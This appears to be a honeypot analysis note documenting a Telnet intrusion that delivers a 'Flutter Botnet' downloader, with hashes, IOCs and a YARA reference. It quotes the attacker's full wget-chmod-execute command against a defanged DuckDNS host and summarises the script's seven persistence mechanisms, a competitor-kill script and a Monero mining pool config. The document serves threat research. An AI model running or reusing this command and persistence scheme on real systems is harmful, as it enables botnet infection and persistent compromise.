# 24 — Telnet: "Flutter Botnet" downloader (`dl.sh`) with multiple persistence

Captured on 2026-12-10 at 06:49 UTC (Telnet, user `root`) from `36.255.97[.]219`. Binaries not in the repo.

## Command received
`cd /tmp; wget -q http://heybich.duckdns[.]org/dl.sh -O b.sh; chmod +x b.sh; sh b.sh; rm -f b.sh`

## `dl.sh` (4962 bytes, SHA-256 `bd0de49bbbe6144e75577270eb49d84b7e504fd213cf79ca067c18274248b893`)
- Header: "Flutter Botnet — Downloader + Persistence". C2 in base64 in the script: `heybich.duckdns[.]org:80`.
- Picks the binary from `uname -m`: `flutter.{x86_64,x86,arm7,arm,arm8,mips,mipsel,ppc,sparc,sh4,m68k}` (11 architectures).
- Downloads with fallback HTTP (curl/wget/busybox) → TFTP → FTP, to `/tmp/.m_http` | `.m_tftp` | `.m_ftp`; runs it with the argument `spread` if it exceeds 10 000 bytes.
- Persistence, 7 mechanisms: cron (`@reboot` and every 5 min), `/etc/rc.local`, systemd unit `bot.service`, `/etc/init.d/99bot`, copy to `/data/local/tmp/bot` (Android), watchdog `/tmp/watchdog.sh` every 30 s, line in `.bashrc`/`.profile`.
- Note: the watchdog only checks `.m_http`; if the download happened via TFTP/FTP it restarts a non-existent file.
- The honeypot did not follow the download: the `flutter.*` binary was not captured and the C2 was not contacted.

## Other files from 2026-12-09/10
| File | SHA-256 | What it is |
|---|---|---|
| `0c99433c…_.k` | `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | 202-byte script, sent with hexadecimal `echo` from `186.179.103[.]146` (Telnet, user `enable`): kills every process whose `/proc/PID/exe` is "(deleted)", i.e. binaries deleted after launch. Competitor cleanup. Not attributed to Flutter. |
| `a295cf73…_ssh_.kw95547.json` | `a295cf73ccbdd6aa7f437350cbd0b89cb37ae2c05722e035d46571445c9b95ab` | XMRig `kworker` config: same pool `gulf.moneroocean[.]stream:10128` and same `rig-id` `n87` as folder 23 (there `sysd`), delivered via `scp` from `79.112.109[.]134` (SSH, user `support`) to `~/.cache/kworker.json`. Probably the same actor. Archived in `23_Redis_Cron_XMRig_Linux`. |
| `5c96759f…_telnet_3gOHvDP_vCs` | `5c96759f597e5f1aff8d260a2775c9fa401b86da2158d93b3beb71875e6050bb` | YouTube page (marker `?sexybot`), not malware. Archived in `02_Mirai_HTTP_Stager`. |

## Detection
`../yara/flutter_downloader.yar`; IOCs in `ioc_feeds/`.
